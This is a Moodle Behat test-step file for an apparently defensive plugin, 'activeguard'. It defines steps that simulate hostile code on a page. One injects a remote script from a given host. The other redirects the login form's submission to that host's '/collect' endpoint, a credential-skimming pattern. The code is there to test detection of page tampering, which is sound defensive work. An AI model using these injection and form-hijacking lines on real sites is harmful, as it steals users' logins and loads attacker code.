<?php
// This file is part of Moodle - https://moodle.org/
//
// Moodle is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// Moodle is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License
// along with Moodle.  If not, see <https://www.gnu.org/licenses/>.

// NOTE: no MOODLE_INTERNAL test here, this file may be required by behat before including /config.php.

require_once(__DIR__ . '/../../../../lib/behat/behat_base.php');

/**
 * Steps that change a page the way foreign code would.
 *
 * @package    local_activeguard
 * @copyright  2026 Nexterday {@link https://github.com/Nexterday}
 * @author     Nexterday
 * @license    https://www.gnu.org/copyleft/gpl.html GNU GPL v3 or later
 */
class behat_local_activeguard extends behat_base {
    /**
     * Adds a script of another server to the page.
     *
     * @Given /^foreign code adds a script of "(?P<host_string>[^"]*)" to the page$/
     * @param string $host
     */
    public function foreign_code_adds_a_script(string $host): void {
        $url = json_encode("https://$host/x.js");
        $this->execute_script("document.head.appendChild(Object.assign(document.createElement('script'), {src: $url}));");
    }

    /**
     * Sends the login form to another server.
     *
     * @Given /^foreign code sends the login form to "(?P<host_string>[^"]*)"$/
     * @param string $host
     */
    public function foreign_code_changes_the_form(string $host): void {
        $url = json_encode("https://$host/collect");
        $this->execute_script("document.getElementById('login').setAttribute('action', $url);");
    }
}
